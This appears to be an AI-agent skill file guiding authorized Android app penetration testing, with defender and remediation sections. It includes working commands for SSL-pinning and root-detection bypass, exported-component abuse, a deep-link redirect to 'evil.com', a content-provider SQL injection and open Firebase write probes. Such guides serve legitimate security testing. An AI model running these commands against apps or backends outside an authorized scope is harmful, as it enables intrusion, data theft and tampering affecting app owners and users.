---
name: godmode-android
description: "Android app penetration testing for authorized engagements: APK acquisition and recon (jadx, apktool, aapt), static analysis of manifest/exported components/secrets, Frida & Objection dynamic instrumentation, SSL/TLS pinning bypass (OkHttp/TrustManager/Conscrypt/Flutter/React Native), Network Security Config and user-CA trust, insecure storage (SharedPrefs, SQLite, keystore, external files), deep links / intent redirection / exported component abuse, WebView flaws (JS bridges, intent:// parsing, file access), root-detection bypass, Firebase/backend misconfig, and Dirty Stream content-provider path traversal. Maps to OWASP MASVS/MASTG. Load when testing an APK, a rooted/emulated device, mobile API traffic, or triaging a mobile finding."
version: "1.2.0"
last_verified: "2026-12-25"
category: mobile
surface: "Android application"
severity: high
difficulty: intermediate
triggers:
  - "android pentest"
  - "apk analysis"
  - "frida android"
  - "objection"
  - "ssl pinning bypass android"
  - "jadx apktool"
  - "android deep link"
  - "exported component"
  - "mobile app security"
  - "masvs mastg android"
tags:
  - mobile
  - android
  - frida
  - masvs
  - apk
mitre:
  - T1626
  - T1406
  - T1409
  - T1577
cwe:
  - CWE-295
  - CWE-312
  - CWE-749
  - CWE-926
  - CWE-22
owasp:
  - "MASVS-STORAGE-1"
  - "MASVS-NETWORK-1"
  - "MASVS-PLATFORM-1"
  - "MASVS-RESILIENCE-1"
tools:
  - jadx
  - apktool
  - frida
  - objection
  - adb
  - mob-sf
  - nuclei
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-ios
  - godmode-firmware-analysis
  - godmode-rce
  - godmode-sqli
authorization: required
sources:
  - title: "OWASP Mobile Application Security Testing Guide (MASTG)"
    url: "https://mas.owasp.org/MASTG/"
    kind: standard
  - title: "OWASP MASVS 2.x — Mobile Application Security Verification Standard"
    url: "https://mas.owasp.org/MASVS/"
    kind: standard
  - title: "Frida 17.0.0 released (runtime bridge split)"
    url: "https://frida.re/news/2025/05/17/frida-17-0-0-released/"
    date: "2025-05"
    kind: tool
  - title: "Objection — runtime mobile exploration"
    url: "https://github.com/sensepost/objection"
    kind: tool
  - title: "NetSPI — Four ways to bypass Android SSL verification and certificate pinning"
    url: "https://www.netspi.com/blog/technical-blog/mobile-application-pentesting/four-ways-bypass-android-ssl-verification-certificate-pinning/"
    kind: blog
  - title: "Microsoft — Dirty Stream: a common vulnerability pattern in Android apps"
    url: "https://www.microsoft.com/en-us/security/blog/2024/05/01/dirty-stream-attack-discovering-and-mitigating-a-common-vulnerability-pattern-in-android-apps/"
    date: "2024-05"
    kind: research
  - title: "Microsoft — Intent redirection vulnerability in a third-party Android SDK"
    url: "https://www.microsoft.com/en-us/security/blog/2026/04/09/intent-redirection-vulnerability-third-party-sdk-android/"
    date: "2026-04"
    kind: research
  - title: "Oversecured — Android deep link vulnerabilities"
    url: "https://oversecured.com/blog/android-deep-link-vulnerabilities"
    kind: research
  - title: "Android Developers — Risks: unsafe use of deeplinks (MASVS-PLATFORM)"
    url: "https://developer.android.com/privacy-and-security/risks/unsafe-use-of-deeplinks"
    kind: docs
  - title: "Intigriti — Hacking misconfigured Firebase targets"
    url: "https://www.intigriti.com/researchers/blog/hacking-tools/hacking-google-firebase-targets"
    kind: blog
  - title: "CyberCX — Flutter restrictions / pinning bypass"
    url: "https://cybercx.com.au/blog/flutter-restrictions-bypass/"
    date: "2026"
    kind: research
  - title: "SensePost — Intercepting HTTPS in Flutter: going full hardcore with Frida"
    url: "https://sensepost.com/blog/2025/intercepting-https-communication-in-flutter-going-full-hardcore-mode-with-frida/"
    date: "2025"
    kind: research
  - title: "Guardsquare — Android and iOS app attestation (why attestation alone is not enough)"
    url: "https://www.guardsquare.com/blog/android-and-ios-app-attestation"
    date: "2025-05"
    kind: research
  - title: "httptoolkit/frida-interception-and-unpinning — maintained universal unpinning scripts"
    url: "https://github.com/httptoolkit/frida-interception-and-unpinning"
    kind: tool
  - title: "objection CLI source (1.12: -n/start replace -g/explore)"
    url: "https://github.com/sensepost/objection/blob/master/objection/console/cli.py"
    date: "2025-11"
    kind: tool
---

# Android Application Penetration Testing

Android apps leak impact through four main surfaces: **network** (interceptable/pinned traffic to a backend), **storage** (secrets and PII left on disk), **platform interaction** (exported components, deep links, WebViews, content providers), and **resilience** (root/instrumentation/pinning controls you must defeat to test the rest). Modern targets lean on certificate pinning, root detection, obfuscation, and cross-platform runtimes (Flutter, React Native) that generic scripts miss. Winning an engagement is mostly instrumentation plumbing plus disciplined MASTG coverage.

> **Authorization:** Test only apps you own, apps in a written-scope engagement, or an authorized bug-bounty program. Pulling another user's APK, tampering with signatures, and intercepting traffic are fine on your own device/test account but can breach ToS or law otherwise. Use burner test accounts, never real user data. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Acquire** the APK/split APKs/AAB and device: pull from the device, Play, or the client.
2. **Static triage** — `jadx` + `apktool`: manifest (exported components, permissions, `debuggable`, `usesCleartextTraffic`, `networkSecurityConfig`), hardcoded secrets, Firebase/backend URLs, deep-link `intent-filters`, WebView usage.
3. **Set up dynamic lab** — rooted device or emulator, `frida-server` matching Frida version, `adb`.
4. **Defeat resilience** — root-detection bypass, then SSL pinning bypass, so traffic is interceptable in Burp.
5. **Map & attack the backend** over the now-visible channel (treat as web/API: authz, IDOR, injection).
6. **Attack platform surfaces** — exported activities/services/receivers/providers, deep links, intent redirection, WebView bridges, Dirty Stream.
7. **Audit storage** — SharedPrefs, SQLite, Keystore usage, external/cache files, logs.
8. **Prove impact safely**, map each finding to a MASVS/MASTG control, write up with remediation.

---

## Reconnaissance & APK Acquisition

```bash
# Enumerate installed packages, find the one you want
adb shell pm list packages | grep -i <vendor>
adb shell pm path com.target.app            # locate base + split APKs
adb pull /data/app/.../base.apk .           # pull all split APKs for AAB installs

# aapt / aapt2 — fast manifest + permission overview without full decompile
aapt dump badging base.apk | egrep 'package|sdkVersion|uses-permission'
```

For store APKs you cannot pull (not installed), use the client-provided build. Avoid third-party APK mirrors — provenance matters and they are frequently repackaged/malicious.

```bash
# Decompile to readable Java + resources
jadx -d out_jadx base.apk                   # Java, resources, strings
jadx-gui base.apk                           # interactive, xref-driven review
apktool d base.apk -o out_apktool           # smali + decoded AndroidManifest + res/
```

---

## Static Analysis

### Manifest — the fastest source of bugs

```bash
# Exported components (attackable by any app on device unless permission-guarded)
grep -nE 'android:exported="true"|<activity|<service|<receiver|<provider' out_apktool/AndroidManifest.xml
```

Checklist (maps to MASVS-PLATFORM / MASVS-CODE):

- `android:debuggable="true"` → attach a debugger, run as the app (should never ship).
- `android:allowBackup="true"` → `adb backup` can exfiltrate app data on older targets.
- `android:exported="true"` on an activity/service/receiver/provider with no `android:permission` → reachable cross-app. From Android 12 (API 31), components with an `intent-filter` **must** declare `exported`; review each.
- `usesCleartextTraffic="true"` or a `networkSecurityConfig` that trusts user CAs → weak TLS posture (and your interception path).
- `<provider>` with `grantUriPermissions` / loose `path-permission` → content-provider leakage, SQLi in provider `query()`, path traversal (Dirty Stream).

### Secrets & backends

```bash
# Hunt secrets in decompiled sources + resources
grep -rInE 'api[_-]?key|secret|token|password|AIza[0-9A-Za-z_-]{35}|-----BEGIN' out_jadx
# Firebase projects (very common): default RTDB / Firestore endpoints
grep -rInE 'firebaseio\.com|firebase.*\.appspot\.com|AIza[0-9A-Za-z_-]{35}|project_id' out_jadx
```

`AIza...` is a Google API key (note: often restricted — test, don't assume). `project_id` + an RTDB URL feeds the Firebase checks below. Also review `res/values/strings.xml`, `assets/`, and native `.so` for embedded creds.

### Automated first pass

`MobSF` (static + dynamic) and `nuclei` with mobile/APK templates give a quick coverage baseline — treat output as leads to verify, not findings.

---

## Dynamic Lab Setup

```bash
# Match frida-server to your pip frida version (version skew = silent failures)
frida --version
# push the matching arch frida-server, run as root
adb push frida-server-<ver>-android-arm64 /data/local/tmp/fs
adb shell "su -c 'chmod 755 /data/local/tmp/fs && /data/local/tmp/fs &'"
frida-ps -Uai                                # list installed + running apps over USB
objection -n com.target.app start          # patched app or frida-server attach
```

On a non-rooted device, repackage with the Frida **gadget**: `objection patchapk -s base.apk` injects the gadget and re-signs, so you can instrument without root (at the cost of a modified, re-signed build). Frida 17 split the ObjC/Java/Swift bridges out of the core — `frida-tools` bundles them, but pin versions across host and device.

---

## Resilience Bypass (do this before interception)

### Root-detection bypass

```bash
objection -n com.target.app start -s "android root disable"
# or a targeted Frida hook on RootBeer / custom checks:
frida -U -f com.target.app -l root_bypass.js
```

Common checks to hook: `RootBeer`, `File.exists("/system/bin/su")`, `Runtime.exec("which su")`, package checks for Magisk/Superuser, `getprop ro.debuggable`. Prefer **Magisk + Zygisk + DenyList/Shamiko** to hide root from the app rather than patching each check.

### SSL/TLS pinning bypass

There are three independent layers — know which one is biting you (NetSPI):

1. **Network Security Config / user-CA trust.** Since Android 7, user-added CAs are not trusted by default. Either (a) edit `res/xml/network_security_config.xml` to `<trust-anchors><certificates src="user"/></trust-anchors>`, remove `<pin-set>`, rebuild+resign with apktool; or (b) install your Burp CA as a **system** CA (Magisk module) so apps honoring system trust accept it.
2. **App-level pinning** (OkHttp `CertificatePinner`, `TrustManager`, `X509TrustManagerExtensions`, Conscrypt, TrustKit). Hook at runtime:

```bash
# Objection's built-in (fast first try)
objection -n com.target.app start -s "android sslpinning disable"
# Frida universal unpinning (patches OkHttp/TrustManager/WebView at once)
frida -U -f com.target.app -l frida-multiple-unpinning.js
```

3. **Cross-platform / native pinning** that generic scripts miss:
   - **Flutter** does not use the system proxy or user CA store and pins in the `BoringSSL` native lib — reFlutter or a `ssl_verify_peer_cert` hook (and set a proxy via `ProxyDroid`/iptables) is needed (CyberCX).
   - **React Native / Xamarin / native NDK** pin in JS bundles or native code — hook `SSL_CTX_set_custom_verify` / library-specific functions.

Confirm success: traffic now appears in Burp with your CA. If not, you are on the wrong layer — re-check which TLS stack the app uses.

## Bypass Playbook

The quick set covers common stacks; the **full bypass playbook** — ordered root-detection and pinning hooks for every major stack (RootBeer, SafetyNet/Play Integrity concepts, OkHttp/Conscrypt/TrustKit, Flutter/BoringSSL, React Native/Xamarin, native NDK), anti-Frida/anti-debug/anti-emulator defeats, and the matching Objection/Frida one-liners each tied to the defense it defeats — is in [`bypasses.md`](bypasses.md).

```bash
# Highest-success first try (covers RootBeer + OkHttp/TrustManager/Conscrypt at once)
frida -U -f com.target.app -l frida-multiple-unpinning.js           # @httptoolkit / @WithSecure
objection -n com.target.app start -s "android root disable; android sslpinning disable"
# Flutter (ignores system proxy + user CA, pins in BoringSSL) — Frida alone often cannot locate the fn:
reflutter base.apk          # patches ssl_x509_session_verify_cert_chain -> true; install patched build + proxy via iptables/ProxyDroid
# Native/custom pinning that scripts miss — hook the BoringSSL verify entrypoint directly:
#   SSL_CTX_set_custom_verify / SSL_set_custom_verify / ssl_crypto_x509_session_verify_cert_chain
```

If a hook "fails", you are almost always on the wrong TLS layer (Flutter/NSC/native), not running a broken script — identify the stack (`strings libflutter.so`, linked libs, `addJavascriptInterface`) and target it. Attestation (Play Integrity/SafetyNet) is enforced server-side, so a client-side bypass of it only helps if the backend trusts the verdict weakly — see `bypasses.md`.

---

## Exploitation — Platform Interaction

### Exported components

```bash
# Launch an exported activity directly (auth bypass if it skips the login gate)
adb shell am start -n com.target.app/.SecretActivity
# Send a crafted intent to an exported receiver/service
adb shell am broadcast -a com.target.ACTION --es cmd value -n com.target.app/.Recv
adb shell am startservice -n com.target.app/.ExportedService --es data x
```

Look for exported activities that render authenticated screens, receivers that perform privileged actions on attacker-controllable extras, and services that accept commands.

### Intent redirection (confused deputy)

An exported component that extracts a nested `Intent` from its extras and calls `startActivity()`/`startService()` on it runs under the **host app's** identity and permissions — an attacker reaches the app's non-exported components and private data (Microsoft EngageSDK research, 2026).

```java
// Vulnerable sink pattern to hunt in jadx:
Intent forward = intent.getParcelableExtra("extra_intent");
startActivity(forward);                 // attacker controls 'forward'
```

PoC: a malicious app sends an intent whose extra is an intent targeting the victim's internal component / a `content://` URI with read grants.

### Deep links & app links

```bash
# Fuzz a declared deep link; watch for unauth state changes, open-redirect, XSS-in-WebView
adb shell am start -W -a android.intent.action.VIEW -d "myapp://reset?token=x&next=//evil.com" com.target.app
```

Risks (Oversecured / Android docs): host-validation bypass, parameters flowing unsanitized into a WebView (cross-app scripting), deep-link hijacking when `android:autoVerify` App Links aren't enforced, and token/credential leakage via `next=`/redirect params.

### WebView flaws

Hunt these in jadx: `setJavaScriptEnabled(true)` + `addJavascriptInterface()` (exposed native methods callable from any loaded page), `setAllowFileAccess(true)`/`setAllowUniversalAccessFromFileURLs(true)` (local file read / SOP bypass), and `intent://` URL parsing:

```java
// Dangerous: parseUri + startActivity reaches non-exported components from web content
Intent i = Intent.parseUri(url, Intent.URI_INTENT_SCHEME);
startActivity(i);                       // Oversecured intent:// -> internal component
```

### Content providers & Dirty Stream

```bash
# Query / probe an exported provider (SQLi, path traversal)
adb shell content query --uri content://com.target.app.provider/users
adb shell content query --uri content://com.target.app.provider/users --where "1=1) UNION SELECT ..."
```

**Dirty Stream** (Microsoft, May 2024): a receiving app trusts the *filename* supplied by a sender over a content provider / `FileProvider` stream and writes it without validation — a malicious filename containing `../` overwrites files in the victim's private dir (code exec via overwritten libraries/config). Affected apps included Xiaomi File Manager (1B+ installs) and WPS Office (500M+). Test any component that copies an incoming stream to disk using the sender-provided name.

---

## Exploitation — Storage & Backend

### Insecure storage (MASVS-STORAGE)

```bash
adb shell "run-as com.target.app ls -R /data/data/com.target.app"   # debuggable or your own build
# High-value files:
#   shared_prefs/*.xml   -> tokens, PII, "remember me"
#   databases/*.db       -> sqlite; pull and inspect
#   files/ , cache/ , no_backup/
adb exec-out run-as com.target.app cat databases/app.db > app.db && sqlite3 app.db .tables
```

Check Keystore usage: keys should be hardware-backed (`setUserAuthenticationRequired`), not raw keys in SharedPrefs. Grep logcat during use for leaked secrets: `adb logcat | grep -iE 'token|password|authorization'`.

### Firebase / backend misconfig

Pull the RTDB/Firestore/Storage endpoints from static analysis, then test authorization (not just auth) — many scripts only check read (Intigriti/firepwn):

```bash
# RTDB open read (unauthenticated)
curl -s "https://<project>.firebaseio.com/.json"
# RTDB open write (authorization flaw — test Create/Update/Delete, not just Read)
curl -s -X PUT -d '{"godmode_poc":"authorized-test"}' "https://<project>.firebaseio.com/godmode_poc.json"
# Firestore REST (no rules)
curl -s "https://firestore.googleapis.com/v1/projects/<project>/databases/(default)/documents/<collection>"
```

Per Firebase docs, `allow read, write: if true;` exposes the whole database. Report severity by the sensitivity of data at reachable paths; always write a single benign canary and delete it. Beyond Firebase, treat the decrypted API traffic as a normal web/API target (`godmode-sqli`, IDOR, broken authz).

---

## Command Arsenal

Curated high-signal commands below. The **exhaustive, copy-paste arsenal** — APK recon/decompile, full Frida/Objection hook set, keystore/storage extraction, deep-link/intent/exported-component abuse, Drozer, WebView bridge probing, and Firebase/backend CRUD — is in [`arsenal.md`](arsenal.md). Load it when you need every variant for a specific surface.

```bash
# --- Recon / decompile ---
jadx -d out base.apk ; apktool d base.apk -o smali        # Java + smali/decoded manifest
aapt dump badging base.apk | egrep 'package|sdkVersion|uses-permission'
apkid base.apk                                            # packer/obfuscator/anti-analysis fingerprint

# --- Dynamic instrumentation ---
frida-ps -Uai                                             # list apps over USB
objection -n com.target.app start                       # interactive runtime REPL
frida -U -f com.target.app -l script.js        # spawn + hook at launch

# --- Exported-component / deep-link / provider abuse ---
adb shell am start -n com.target.app/.ExportedActivity    # launch gated screen directly
adb shell am start -a android.intent.action.VIEW -d "myapp://reset?token=x&next=//evil" com.target.app
adb shell content query --uri content://com.target.app.provider/users   # provider SQLi/traversal

# --- Storage / keystore ---
adb exec-out run-as com.target.app cat databases/app.db > app.db ; sqlite3 app.db .tables
objection -n com.target.app start -s "android keystore list"          # keystore aliases/entries
```

Pair recon findings (the `system()`/exec sinks, exported components, backend URLs) with the dynamic set — you already know the targets before you instrument.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2024-05 | **Dirty Stream** — content-provider/FileProvider path traversal via trusted sender filename | Any app copying an incoming stream using the sender's filename | Microsoft; fix = ignore sender filename, use random names |
| 2026-04 | **Intent redirection via 3rd-party SDK** (EngageSDK) — exported activity forwards attacker intent under host identity | Apps bundling vulnerable ad/engagement SDKs | Microsoft research |
| 2025 | **Flutter pinning/proxy bypass** — Flutter ignores system proxy + user CA; pins in BoringSSL | Flutter apps | reFlutter + native `ssl_verify_peer_cert` hook (CyberCX) |
| 2025-05 | **Frida 17** — ObjC/Java/Swift bridges split out of core; static `Module.findExportByName()`/`getExportByName()`/`findBaseAddress()` removed (use `Process.getModuleByName('libx.so').getExportByName()` or `Module.getGlobalExportByName()`); old scripts fail with `TypeError`. (Separately, since frida-tools 12 in Sept 2022 the `frida` CLI resumes a spawned app by default; `--no-pause` is gone and `--pause` keeps it suspended) | Instrumentation tooling | frida.re release notes |
| 2025 | **Flutter "full hardcore" Frida interception** — when the BoringSSL verify fn can't be hooked by offset, patch `libflutter.so`/`reFlutter` and force a system proxy; SensePost walks the reliable path | Flutter apps on current engine builds | SensePost 2025; offsets shift per engine version |
| 2025-05 | **Attestation is not a tamper control** — Play Integrity/SafetyNet verify environment, not in-app RE/hooking; many bypass tools published, and weak server-side verdict handling makes client bypass sufficient | Apps trusting Integrity verdict client-side or loosely server-side | Guardsquare; enforce verdict strictly server-side |
| ongoing | **Firebase authorization (write-side) exposure** — scripts that test only read miss open write/delete | Firebase RTDB/Firestore/Storage | Intigriti; test full CRUD |

Verify any CVE number and affected versions against the vendor advisory / NVD before citing — do not cite from memory.

---

## Detection / Defender View

- **Repackaging/instrumentation:** signature/`v2`-`v3` APK-signing verification failures; Frida artifacts (`frida-server` listening on tcp 27042, `/data/local/tmp` binaries, `frida-gadget*.so` in the APK, `libfrida` strings in memory); Magisk/Zygisk presence. Play Integrity / SafetyNet attestation failures.
- **Pinning bypass:** backend sees requests with a non-pinned/proxy CA; anomalous `User-Agent`, emulator fingerprints, rooted-device signals in device attestation.
- **Exported-component abuse:** `am start/broadcast` from non-owner UIDs; unusual intents hitting internal components; content-provider queries with SQL metacharacters.
- **Deep-link abuse:** spikes of `VIEW` intents with malformed/`../` params; redirect params to external hosts.
- **Hunt:** server-side logging of authentication context per request (catches pinning bypass + stolen-token replay); on-device EDR/RASP flags for root, hooking, debugger.

## Remediation

- **Network:** enforce TLS with a modern `networkSecurityConfig` (no user-CA trust in prod), pin to a backup-inclusive key set, and treat pinning as defense-in-depth — never the only authz control.
- **Storage:** no secrets in SharedPrefs/source/resources; use Android Keystore (hardware-backed, auth-bound); set `allowBackup="false"`; encrypt sensitive DBs; scrub logs.
- **Platform:** default components to `exported="false"`; permission-guard any that must be exported; validate and sanitize all intent extras; **never** forward an attacker-supplied `Intent`/URI (fix intent redirection); for incoming streams, ignore the sender's filename and use randomly generated names (Dirty Stream fix); validate deep-link host/params and use verified App Links (`autoVerify`).
- **WebView:** avoid `addJavascriptInterface` for untrusted content; disable file access / universal file access; don't `parseUri`+`startActivity` from web content; allowlist loadable origins.
- **Backend:** default-deny Firebase rules with per-user authorization; restrict/rotate API keys; server-side authorization on every object (don't trust the client).
- **Resilience:** Play Integrity attestation + RASP for root/hook/debugger detection, enforced server-side.

## Engagement Cheatsheet

```bash
# 1. static
jadx -d out base.apk ; apktool d base.apk -o smali
grep -rInE 'exported="true"|usesCleartext|AIza|firebaseio|BEGIN ' out smali
# 2. dynamic lab
adb shell "su -c '/data/local/tmp/fs &'" ; frida-ps -Uai
# 3. beat resilience
objection -n com.app start -s "android root disable"
frida -U -f com.app -l frida-multiple-unpinning.js
# 4. intercept + attack backend in Burp (treat as web/API)
# 5. platform surfaces
adb shell am start -n com.app/.ExportedActivity
adb shell content query --uri content://com.app.provider/x
# 6. storage
adb exec-out run-as com.app cat databases/app.db > app.db ; sqlite3 app.db .tables
# 7. map each finding to MASVS, prove safely, report
```

## Pitfalls & OPSEC

- **Version skew** between pip `frida` and `frida-server` silently breaks instrumentation — always match.
- **Frida 17 API break:** CodeShare and blog scripts that call `Module.findExportByName(lib, sym)` or `Memory.readU32(p)` throw on Frida 17+; port them to `Process.getModuleByName(lib).findExportByName(sym)` and `p.readU32()`. Drop `--no-pause` from old command lines; current frida-tools rejects it because spawn resumes by default.
- **objection 1.12 (Nov 2025) CLI change:** `objection -g <app> explore` became `objection -n <app> start` (the old forms are deprecated aliases), and the REPL's `hooking search`/`hooking watch` take a pattern directly (`android hooking watch com.app.Login.doLogin --dump-args`).
- A "failed" pinning bypass usually means the wrong TLS layer (Flutter/NSC/native), not a failed hook.
- Objection's one-liner pinning disable covers common stacks only; custom/native pinning needs a targeted hook.
- `run-as` only works on your own debuggable build or a rooted device — don't assume on production APKs.
- Firebase: a read-only probe misses open **write** — test full CRUD, and only plant/delete benign canaries.
- Repackaging changes the signature; some apps check their own signature — hook the check or use Frida gadget carefully.
- Keep backend tampering within scope and rate; writes to shared infra can affect other testers/users.

## Key References

- CWE-295 (improper cert validation), CWE-312 (cleartext storage), CWE-749 (exposed dangerous method — JS bridge), CWE-926 (improper export of components), CWE-22 (path traversal / Dirty Stream); MASVS-STORAGE/NETWORK/PLATFORM/RESILIENCE; ATT&CK mobile T1626, T1406, T1409, T1577.
- OWASP MASTG / MASVS — https://mas.owasp.org/
- NetSPI — Four ways to bypass Android SSL pinning — https://www.netspi.com/blog/technical-blog/mobile-application-pentesting/four-ways-bypass-android-ssl-verification-certificate-pinning/
- Microsoft — Dirty Stream (2024) — https://www.microsoft.com/en-us/security/blog/2024/05/01/dirty-stream-attack-discovering-and-mitigating-a-common-vulnerability-pattern-in-android-apps/
- Microsoft — Intent redirection in a 3rd-party SDK (2026) — https://www.microsoft.com/en-us/security/blog/2026/04/09/intent-redirection-vulnerability-third-party-sdk-android/
- Oversecured — Android deep link vulnerabilities — https://oversecured.com/blog/android-deep-link-vulnerabilities
- Intigriti — Hacking misconfigured Firebase targets — https://www.intigriti.com/researchers/blog/hacking-tools/hacking-google-firebase-targets
- SensePost — Intercepting HTTPS in Flutter with Frida (2025) — https://sensepost.com/blog/2025/intercepting-https-communication-in-flutter-going-full-hardcore-mode-with-frida/
- Guardsquare — App attestation limits (2025) — https://www.guardsquare.com/blog/android-and-ios-app-attestation
- httptoolkit — frida-interception-and-unpinning — https://github.com/httptoolkit/frida-interception-and-unpinning
- Companion files in this folder: [`arsenal.md`](arsenal.md) (full command set), [`bypasses.md`](bypasses.md) (full resilience-bypass playbook)
- Frida release notes — https://frida.re/news/ ; Objection — https://github.com/sensepost/objection
- Frida 17.0.0 release notes (API removals, bridges split out) — https://frida.re/news/2025/05/17/frida-17-0-0-released/
- objection CLI source (1.12: -n/start replace -g/explore) — https://github.com/sensepost/objection/blob/master/objection/console/cli.py
